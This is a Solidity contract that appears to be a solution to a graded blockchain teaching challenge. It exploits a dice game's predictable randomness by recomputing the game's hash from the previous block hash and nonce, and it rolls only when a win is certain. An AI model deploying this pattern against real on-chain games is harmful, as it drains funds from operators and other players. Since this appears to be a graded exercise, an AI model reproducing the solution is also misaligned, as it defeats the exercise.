pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;
    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address to, uint256 amount) public onlyOwner {
        require(address(this).balance >= amount, "Not enough balance");
        payable(to).transfer(amount);
    }
    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() public {
        require(address(this).balance >= 0.002 ether, "Not enough balance");
        
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 rroll = uint256(hash) % 16;
        
        require(rroll <= 5, "Not a winning roll");
        diceGame.rollTheDice{value: 0.002 ether}();
    }
    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
